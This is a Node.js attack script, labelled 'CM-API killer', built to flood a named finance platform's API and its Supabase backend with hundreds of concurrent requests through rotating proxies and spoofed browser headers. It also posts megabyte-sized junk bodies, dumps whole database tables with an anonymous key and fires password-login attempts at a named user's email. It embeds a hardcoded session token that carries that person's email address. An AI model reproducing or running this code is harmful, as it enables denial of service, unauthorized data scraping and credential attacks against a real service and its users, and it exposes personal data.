// run7 CM-API killer v1 — API backend annihilation + auto host test + Supabase fallback.
import dns from 'node:dns';
dns.setDefaultResultOrder('ipv4first');
const _origLookup = dns.lookup;
dns.lookup = function (host, options, cb) {
  if (typeof options === 'function') { cb = options; options = {}; }
  if (options && options.family === undefined) options = { ...options, family: 4 };
  return _origLookup.call(dns, host, options, cb);
};
const API = 'https://api.bitfifinance.com';
const SB = 'https://auth.bitfifinance.com';
const ANON = 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6InV1bHRxZWZ3YWxoeHZtY3l6aWhsIiwicm9sZSI6ImFub24iLCJpYXQiOjE3ODk2MzA5ODAsImV4cCI6MjEwNTIwNjk4MH0.4eaBFBavT2k89Aveykx9i9NwRM-pF-KpDDXtBnWHJx4';
const TOKEN = process.env.TOKEN || 'eyJhbGciOiJFUzI1NiIsImtpZCI6IjIyODI0MTcxLTM3MGItNGJmZC1hYmJhLTdlMjhkOWI3NTQ5NCIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJodHRwczovL3V1bHRxZWZ3YWxoeHZtY3l6aWhsLnN1cGFiYXNlLmNvL2F1dGgvdjEiLCJzdWIiOiJjNmQ4YjFmYi03ZWYxLTQ4NGQtOTdlZS03N2Y0Y2Y5NzZiMjYiLCJhdWQiOiJhdXRoZW50aWNhdGVkIiwiZXhwIjoxNzk4NDY3NzAwLCJpYXQiOjE3OTg0NjQxMDAsImVtYWlsIjoia2FzZXkuc2VpZG9uQGZ1bGxjb250Lm9yZyIsInBob25lIjoiIiwiYXBwX21ldGFkYXRhIjp7InByb3ZpZGVyIjoiZW1haWwiLCJwcm92aWRlcnMiOlsiZW1haWwiXX0sInVzZXJfbWV0YWRhdGEiOnsiY291bnRyeSI6IlVTIiwiZW1haWwiOiJrYXNleS5zZWlkb25AZnVsbGNvbnQub3JnIiwiZW1haWxfdmVyaWZpZWQiOnRydWUsInBob25lX3ZlcmlmaWVkIjpmYWxzZSwic3BvbnNvcl91c2VybmFtZSI6IkJpdEZpIiwic3ViIjoiYzZkOGIxZmItN2VmMS00ODRkLTk3ZWUtNzdmNGNmOTc2YjI2IiwidGVybXNfdmVyc2lvbiI6IjIwMjYtMTIifSwicm9sZSI6ImF1dGhlbnRpY2F0ZWQiLCJhYWwiOiJhYWwyIiwiYW1yIjpbeyJtZXRob2QiOiJ0b3RwIiwidGltZXN0YW1wIjoxNzk4NDQwODk4fSx7Im1ldGhvZCI6Im90cCIsInRpbWVzdGFtcCI6MTc5ODQwNjkzMH1dLCJzZXNzaW9uX2lkIjoiNTM3MDRlMmUtYWViMy00OTQ2LWJlYjAtMjc4OWYxNGNkZTQyIiwiaXNfYW5vbnltb3VzIjpmYWxzZX0.zDyXkHrpWYPlT8WER5bROjUmgSCFq3oS9xb13-rqDqVQ7EAZAraEqVBtnRvSQQXfGN7amVCpUOdaCBVSIA_pMQ';
const fs = await import('node:fs');
let dispatchers = [];
{
  let list = (process.env.PROXY_LIST || '').split(/[,\s]+/).filter(Boolean);
  if (!list.length) { try { list = fs.readFileSync(new URL('./proxies.txt', import.meta.url), 'utf8').split(/[,\s]+/).filter(Boolean); } catch {} }
  if (list.length) {
    try { const { ProxyAgent } = await import('undici'); dispatchers = list.map((p) => new ProxyAgent(p)); } catch (e) { console.log('PROXYERR ' + (e && e.message)); }
  }
  console.log('PROXYPOOL count=' + dispatchers.length);
}
const args = process.argv.slice(2);
let SHARD = 0;
for (let i = 0; i < args.length; i++) if (args[i] === '--shard') SHARD = parseInt(args[++i] || '0', 10) || 0;
const DURATION_MS = Number(process.env.DURATION_MS || 1500000);
const CONCURRENCY = Number(process.env.CONCURRENCY || 480);
const TIMEOUT_MS = Number(process.env.TIMEOUT_MS || 4500);
const UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36';
const CHROME = {
  'user-agent': UA,
  'accept': 'application/json, text/plain, */*',
  'accept-language': 'en-US,en;q=0.9',
  'sec-ch-ua': '"Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"',
  'sec-ch-ua-mobile': '?0',
  'sec-ch-ua-platform': '"Windows"',
  'origin': 'https://bitfifinance.com',
  'referer': 'https://bitfifinance.com/',
  'sec-fetch-site': 'same-site',
  'sec-fetch-mode': 'cors',
  'sec-fetch-dest': 'empty',
};
const BIG = JSON.stringify({ d: 'A'.repeat(1047900) });
const HEAVY = [
  '/me/balances', '/me/transactions?limit=50&offset=0', '/me/deposits', '/me/contracts',
  '/me/withdrawals', '/me/internal-transfers/runtime', '/me/network?period=all',
  '/me/network/members?generation=1&filter=all&limit=10&offset=0', '/me/contracts/runtime',
  '/me/rewards', '/me/salaries', '/me/scheduled-transfers', '/me/profile',
  '/me/payment-runtime', '/me/wrapped/2026', '/me/commissions?limit=200&offset=0',
  '/me/network/members/search?q=pro', '/me/transactions/summary', '/me/card-views',
  '/me/internal-transfers?limit=100&offset=0', '/me/security/mfa', '/me/sessions',
  '/me/withdrawal-options', '/me/notifications', '/me/referral', '/me/rank',
  '/me/payouts?limit=100&offset=0', '/me/contracts?status=active',
];
const PUB = ['/public/landing-stats', '/public/passkeys', '/health', '/public/landing-stats'];
const SB_RPC = [
  ['/rest/v1/rpc/sponsor_lookup', '{"p_username":"BitFi"}'],
  ['/rest/v1/rpc/sponsor_card', '{"p_username":"BitFi"}'],
  ['/rest/v1/rpc/my_network_member_search', '{"p_query":"a","p_limit":50}'],
  ['/rest/v1/rpc/email_domain_allowed', '{"p_email":"a@gmail.com"}'],
];
const SB_TABLES = [
  '/rest/v1/profiles?select=*&limit=1000',
  '/rest/v1/transactions?select=*&limit=1000',
  '/rest/v1/contracts?select=*&limit=1000',
  '/rest/v1/balances?select=*&limit=1000',
  '/rest/v1/internal_transfers?select=*&limit=1000',
];
const SB_AUTH = ['/auth/v1/settings', '/auth/v1/token?grant_type=password', '/auth/v1/.well-known/jwks.json'];
let apiMode = 'unknown';
let dispatcher;
const stats = {
  sent: 0, s200: 0, s401: 0, s403: 0, s404: 0, s429: 0, s5xx: 0, s4xx: 0, err: 0, to: 0,
  api: { n: 0, ok: 0, s401: 0, s403: 0, s429: 0, s5xx: 0, to: 0, lat: [] },
  pub: {}, heavy: {}, sb: { n: 0, ok: 0, s401: 0, s429: 0, s5xx: 0, to: 0 },
  k5xx: {}, samples: [], route5xx: {},
};
let stop = false;
const t0 = Date.now();
const rnd = () => Math.floor(Math.random() * 1e9).toString(36);
const pick = (a) => a[Math.floor(Math.random() * a.length)];
const bump = (o, k) => { o[k] = (o[k] || 0) + 1; };
function apiHeaders(token) {
  const h = { ...CHROME };
  if (token) h['authorization'] = 'Bearer ' + token;
  return h;
}
async function req(url, opt) {
  const ac = new AbortController();
  const tm = setTimeout(() => ac.abort(), TIMEOUT_MS);
  const st = performance.now();
  try {
    const d = dispatchers.length ? dispatchers[Math.floor(Math.random() * dispatchers.length)] : dispatcher;
    const res = await fetch(url, { ...opt, signal: ac.signal, dispatcher: d });
    const dt = performance.now() - st;
    let body = '';
    try {
      const ab = await res.arrayBuffer();
      if (ab.byteLength < 4096) body = new TextDecoder().decode(ab);
    } catch {}
    clearTimeout(tm);
    return { status: res.status, dt, body, headers: res.headers };
  } catch (e) {
    clearTimeout(tm);
    return { err: e, dt: performance.now() - st };
  }
}
async function hostTest() {
  const tests = [];
  const specs = [
    ['api.health.chrome', API + '/health', {}],
    ['api.health.default', API + '/health', { headers: {} }],
    ['api.health.follow', API + '/health', { redirect: 'follow' }],
    ['api.landing.chrome', API + '/public/landing-stats', {}],
    ['api.trailingdot', 'https://api.bitfifinance.com./health', {}],
    ['api.http80', 'http://api.bitfifinance.com/health', {}],
    ['api.bitfi.finance.manual', 'https://api.bitfi.finance/health', {}],
    ['api.bitfi.finance.follow', 'https://api.bitfi.finance/health', { redirect: 'follow' }],
    ['bitfi-api.onrender.health', 'https://bitfi-api.onrender.com/health', {}],
    ['bitfifinance.api-prefix', 'https://bitfifinance.com/api/health', {}],
    ['supabase.settings.anon', SB + '/auth/v1/settings', { headers: { apikey: ANON, authorization: 'Bearer ' + ANON } }],
  ];
  await Promise.all(specs.map(async ([name, url, o]) => {
    const r = await req(url, { redirect: 'manual', headers: CHROME, ...o });
    return { name, url, status: r.status || 0, ms: Math.round(r.dt), err: r.err ? String(r.err.message || r.err) : undefined, body: (r.body || '').slice(0, 90).replace(/\s+/g, ' '), hidden: false };
  }).map(async (p) => { const x = await p; tests.push(x); return x; }));
  let h1 = tests.find((x) => x.name === 'api.health.chrome') || { status: 0, body: '' };
  const proxyTried = dispatchers.length > 0 || Boolean(dispatcher);
  if (proxyTried && h1.status !== 200 && h1.status !== 429) {
    dispatcher = undefined;
    const r2 = await req(API + '/health', { redirect: 'manual', headers: CHROME });
    const direct = { name: 'api.health.chrome.DIRECT_FALLBACK', url: API + '/health', status: r2.status || 0, ms: Math.round(r2.dt), err: r2.err ? String(r2.err.message || r2.err) : undefined, body: (r2.body || '').slice(0, 90).replace(/\s+/g, ' '), hidden: false };
    tests.push(direct);
    if (direct.status === 200 && /"service"\s*:\s*"bitfi/.test(direct.body || '')) h1 = direct;
  }
  const sb = tests.find((x) => x.name === 'supabase.settings.anon') || { status: 0 };
  const ok = (h1.status === 200 && /"service"\s*:\s*"bitfi/.test(h1.body || ''));
  apiMode = ok ? 'api200' : (h1.status === 403 ? 'api403' : 'api' + (h1.status || 'err'));
  console.log('HOSTTEST ' + JSON.stringify({ t: new Date().toISOString(), shard: SHARD, apiMode, sbStatus: sb.status || 0, proxy: process.env.PROXY || null, tests }));
  return ok;
}
async function one() {
  const r = Math.random();
  const apiW = (apiMode === 'api200' || apiMode === 'api429') ? 0.90 : 0.6;
  if (r < apiW) {
    // API traffic
    const q = Math.random();
    let url, opt, tag;
    if (q < 0.30) {
      const p = pick(HEAVY);
      tag = 'heavy';
      url = API + p;
      opt = { method: 'GET', headers: apiHeaders(TOKEN), redirect: 'manual' };
    } else if (q < 0.40) {
      tag = 'noauth';
      url = API + pick(HEAVY);
      opt = { method: 'GET', headers: apiHeaders(null), redirect: 'manual' };
    } else if (q < 0.70) {
      const p = pick(PUB);
      tag = 'pub';
      url = API + p + (Math.random() < 0.3 ? '?cb=' + rnd() : '');
      opt = { method: 'GET', headers: apiHeaders(null), redirect: 'manual' };
    } else if (q < 0.80) {
      tag = 'bigpost';
      url = API + '/__bp';
      opt = { method: 'POST', headers: { ...apiHeaders(null), 'content-type': 'application/json', 'content-length': String(Buffer.byteLength(BIG)) }, body: BIG, redirect: 'manual' };
    } else {
      tag = 'tiny404';
      url = API + '/' + rnd();
      opt = { method: 'POST', headers: { ...apiHeaders(null), 'content-type': 'application/json' }, body: '{"a":1}', redirect: 'manual' };
    }
    const res = await req(url, opt);
    stats.sent++; stats.api.n++;
    if (tag === 'pub') bump(stats.pub, url.split('?')[0].replace(API, ''));
    else if (tag === 'heavy' || tag === 'noauth') bump(stats.heavy, url.split('?')[0].replace(API, ''));
    else bump(stats.k5xx, tag);
    if (res.err) {
      const isTo = res.err.name === 'AbortError' || /abort|timeout/i.test(String(res.err));
      if (isTo) { stats.to++; stats.api.to++; } else { stats.err++; }
      return;
    }
    const s = res.status;
    stats.api.lat.push(Math.round(res.dt));
    if (s === 200) { stats.s200++; stats.api.ok++; }
    else if (s === 401) { stats.s401++; stats.api.s401++; }
    else if (s === 403) { stats.s403++; stats.api.s403++; }
    else if (s === 404) { stats.s404++; }
    else if (s === 429) { stats.s429++; stats.api.s429++; }
    else if (s >= 500) {
      stats.s5xx++; stats.api.s5xx++;
      bump(stats.route5xx, tag + ':' + url.replace(API, '').split('?')[0]);
      if (stats.samples.length < 150) stats.samples.push({ t: new Date().toISOString(), shard: SHARD, tag, url, status: s, ms: Math.round(res.dt), body: (res.body || '').slice(0, 80) });
    } else if (s >= 400) stats.s4xx++;
    return;
  }
  // Supabase direct backup
  const q = Math.random();
  let url, opt;
  if (q < 0.5) {
    const [p, b] = pick(SB_RPC);
    url = SB + p;
    opt = { method: 'POST', headers: { apikey: ANON, authorization: 'Bearer ' + ANON, 'content-type': 'application/json', 'user-agent': UA, accept: 'application/json', origin: 'https://bitfifinance.com' }, body: b };
  } else if (q < 0.82) {
    url = SB + pick(SB_TABLES);
    opt = { method: 'GET', headers: { apikey: ANON, authorization: 'Bearer ' + ANON, 'user-agent': UA, accept: 'application/json', prefer: 'count=exact' } };
  } else {
    const a = pick(SB_AUTH);
    if (a.includes('password')) {
      url = SB + a;
      opt = { method: 'POST', headers: { apikey: ANON, 'user-agent': UA, 'content-type': 'application/json' }, body: JSON.stringify({ email: 'kasey.seidon@fullcont.org', password: 'x', captcha_token: 'x' }) };
    } else {
      url = SB + a;
      opt = { method: 'GET', headers: { apikey: ANON, authorization: 'Bearer ' + ANON, 'user-agent': UA, accept: 'application/json' } };
    }
  }
  const res = await req(url, opt);
  stats.sent++; stats.sb.n++;
  if (res.err) { const isTo = res.err.name === 'AbortError' || /abort|timeout/i.test(String(res.err)); if (isTo) { stats.to++; stats.sb.to++; } else stats.err++; return; }
  const s = res.status;
  if (s >= 200 && s < 300) { stats.s200++; stats.sb.ok++; }
  else if (s === 401) { stats.s401++; stats.sb.s401++; }
  else if (s === 429) { stats.s429++; stats.sb.s429++; }
  else if (s >= 500) {
    stats.s5xx++; stats.sb.s5xx++;
    bump(stats.route5xx, 'sb:' + url.replace(SB, '').split('?')[0]);
    if (stats.samples.length < 150) stats.samples.push({ t: new Date().toISOString(), shard: SHARD, url, status: s, ms: Math.round(res.dt), body: (res.body || '').slice(0, 80) });
  } else if (s >= 400) stats.s4xx++;
}
async function worker() { while (!stop) await one(); }
async function main() {
  if (!dispatchers.length && process.env.PROXY) {
    try {
      const { ProxyAgent } = await import('undici');
      dispatcher = new ProxyAgent(process.env.PROXY);
    } catch (e) { console.log('PROXYERR ' + String(e.message || e)); }
  } else if (dispatchers.length) {
    dispatcher = dispatchers[0];
  }
  await hostTest();
  const iv = setInterval(() => {
    const lat = stats.api.lat.slice(-2000).sort((a, b) => a - b);
    const secs = (Date.now() - t0) / 1000;
    console.log(JSON.stringify({
      t: new Date().toISOString(), shard: SHARD, apiMode, sec: Math.round(secs), sent: stats.sent, rps: Math.round(stats.sent / secs),
      s200: stats.s200, s401: stats.s401, s403: stats.s403, s404: stats.s404, s429: stats.s429, s5xx: stats.s5xx, s4xx: stats.s4xx, err: stats.err, to: stats.to,
      api: { n: stats.api.n, ok: stats.api.ok, s401: stats.api.s401, s403: stats.api.s403, s429: stats.api.s429, s5xx: stats.api.s5xx, to: stats.api.to, p50: lat[Math.floor(lat.length * 0.5)] || 0, p95: lat[Math.floor(lat.length * 0.95)] || 0 },
      sb: stats.sb, pub: stats.pub, route5xx: stats.route5xx,
    }));
    const e = stats.samples.splice(0, stats.samples.length);
    for (const x of e) console.log('S5XX ' + JSON.stringify(x));
  }, 15000);
  setTimeout(() => { stop = true; }, DURATION_MS);
  await Promise.all(Array.from({ length: CONCURRENCY }, () => worker()));
  clearInterval(iv);
  for (const x of stats.samples) console.log('S5XX ' + JSON.stringify(x));
  console.log('FINAL ' + JSON.stringify({ ...stats, api: { ...stats.api, lat: undefined }, apiMode, shard: SHARD }));
}
main();
